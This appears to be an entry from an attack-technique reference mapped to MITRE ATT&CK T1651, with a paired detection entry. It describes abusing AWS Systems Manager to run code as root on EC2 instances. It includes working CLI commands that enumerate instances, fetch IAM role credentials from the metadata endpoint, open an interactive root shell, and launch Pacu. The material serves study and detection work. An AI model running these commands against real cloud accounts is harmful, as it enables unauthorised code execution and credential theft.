---
id: aws-ssm-command-exec
title: AWS SSM command execution (SendCommand / StartSession on EC2)
section: AWS / compute plane
phase: Execution
attack:
  tactic: TA0002
  techniques: [T1651]
platform: [cloud]
source: MITRE ATT&CK T1651; Rhino Security Labs / Pacu ec2__* SSM abuse
pair: aws-ssm-command-cloudtrail
---

Once you hold IAM permissions, you do not need SSH, a key pair, or an open port to run code on
an EC2 instance — Systems Manager runs it *for* you, as **root/SYSTEM**, over the AWS control
plane. `ssm:SendCommand` with the `AWS-RunShellScript` (Linux) or `AWS-RunPowerShellScript`
(Windows) document executes an arbitrary command on any instance whose SSM agent is enrolled
and reachable, and the output comes back through the API — no inbound network path to the box
at all. `ssm:StartSession` gives an interactive shell the same way (the attacker-side twin of
`aws ssm start-session`). The only prerequisites are the IAM action and an instance with the
agent and an instance-profile role, both of which are the *default* on Amazon Linux and most
golden AMIs, so this is routinely the quietest lateral-movement and privilege-boundary jump in
an AWS estate: from a developer's creds to code execution inside the VPC, bypassing every
security-group ingress rule. Pacu automates the enumerate-then-run loop. (Cloud — no on-host
target, so no slots.)

```sh
aws ssm describe-instance-information --query 'InstanceInformationList[].InstanceId'
aws ssm send-command --document-name AWS-RunShellScript \
  --targets Key=instanceids,Values=<instance-id> \
  --parameters 'commands=["id","curl http://169.254.169.254/latest/meta-data/iam/security-credentials/"]'
aws ssm start-session --target <instance-id>     # interactive shell as root, no SSH
pacu  # then: run ec2__enum, then the SSM run modules
```
